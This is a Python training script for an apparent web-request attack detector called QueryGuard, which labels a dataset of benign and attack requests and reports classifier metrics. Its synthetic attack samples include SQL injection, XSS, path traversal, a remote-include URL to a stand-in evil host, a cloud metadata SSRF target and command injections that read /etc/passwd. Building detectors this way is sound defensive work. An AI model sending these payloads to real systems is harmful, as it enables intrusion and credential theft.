from __future__ import annotations

import csv
from pathlib import Path
from typing import Any, Dict, List, Tuple

import numpy as np
from sklearn.metrics import accuracy_score, f1_score, precision_score, recall_score
from sklearn.model_selection import train_test_split

from queryguard.ml_detection_engine import fit_and_save_model
from queryguard.payload_analyzer import PayloadAnalyzer

DATASET_PATH = Path("data/csic_dataset.csv")
PATTERNS_PATH = Path("config/attack_patterns.json")
MODEL_PATH = Path("models/queryguard_model.pkl")


def _to_request_payload(payload_text: str, is_attack: bool) -> Dict[str, Any]:
    return {
        "method": "POST",
        "url": "http://localhost/query",
        "params": {"q": payload_text[:80]},
        "body": payload_text,
        "headers": {
            "content-type": "application/x-www-form-urlencoded",
            "user-agent": "QueryGuard-Training-Agent/1.0",
        },
        "cookies": {"sid": "training-session"},
        "ip": "127.0.0.1",
        "timestamp": "2026-01-01T00:00:00+00:00",
        "label": 1 if is_attack else 0,
    }


def _generate_synthetic_rows() -> List[Dict[str, Any]]:
    benign_samples = [
        "search=laptop&sort=price",
        "name=alice&message=hello world",
        "product=book&id=42",
        "page=home&theme=light",
        "comment=great+service",
        "profile=student&lang=en",
        "city=Lahore&country=PK",
        "token=abc123xyz",
        "email=user@example.com",
        "order=100023&status=pending",
    ]

    attack_samples = [
        "id=1' OR '1'='1 --",
        "q=<script>alert(1)</script>",
        "file=../../../../etc/passwd",
        "url=http://evil.example.com/shell.txt",
        "target=http://169.254.169.254/latest/meta-data",
        "cmd=;cat /etc/passwd",
        "exec=$(whoami)",
        "union=UNION SELECT username,password FROM users",
        "img=<img src=x onerror=alert(1)>",
        "path=..\\..\\windows\\system32",
    ]

    rows: List[Dict[str, Any]] = []
    for _ in range(70):
        for sample in benign_samples:
            rows.append(_to_request_payload(sample, is_attack=False))
        for sample in attack_samples:
            rows.append(_to_request_payload(sample, is_attack=True))
    return rows


def _safe_label(value: str) -> int:
    text = (value or "").strip().lower()
    return 0 if text in {"0", "clean", "benign", "normal", "false"} else 1


def _load_rows_from_csv(csv_path: Path) -> List[Dict[str, Any]]:
    with csv_path.open("r", encoding="utf-8", newline="") as fp:
        reader = csv.DictReader(fp)
        rows = list(reader)

    mapped_rows: List[Dict[str, Any]] = []
    for row in rows:
        payload = row.get("payload") or row.get("request") or row.get("query") or ""
        label = row.get("label") or row.get("is_attack") or row.get("target") or "0"

        mapped_rows.append(_to_request_payload(payload, is_attack=bool(_safe_label(label))))
    return mapped_rows


def build_training_matrix(analyzer: PayloadAnalyzer) -> Tuple[np.ndarray, np.ndarray]:
    if DATASET_PATH.exists():
        rows = _load_rows_from_csv(DATASET_PATH)
        source = f"Loaded dataset from {DATASET_PATH}"
    else:
        rows = _generate_synthetic_rows()
        source = "Generated synthetic dataset (data/csic_dataset.csv not found)"

    features: List[np.ndarray] = []
    labels: List[int] = []

    for row in rows:
        label = int(row.pop("label", 0))
        feature_vector, _ = analyzer.analyze(row)
        features.append(feature_vector)
        labels.append(label)

    print(source)
    return np.vstack(features), np.array(labels, dtype=int)


def main() -> None:
    analyzer = PayloadAnalyzer(PATTERNS_PATH)
    X, y = build_training_matrix(analyzer)

    X_train, X_test, y_train, y_test = train_test_split(
        X,
        y,
        test_size=0.2,
        random_state=42,
        stratify=y,
    )

    model = fit_and_save_model(X_train, y_train, MODEL_PATH)

    y_pred = model.predict(X_test)
    accuracy = accuracy_score(y_test, y_pred)
    precision = precision_score(y_test, y_pred, zero_division=0)
    recall = recall_score(y_test, y_pred, zero_division=0)
    f1 = f1_score(y_test, y_pred, zero_division=0)

    print("Model trained and saved:", MODEL_PATH)
    print(f"Accuracy : {accuracy:.4f}")
    print(f"Precision: {precision:.4f}")
    print(f"Recall   : {recall:.4f}")
    print(f"F1 Score : {f1:.4f}")


if __name__ == "__main__":
    main()
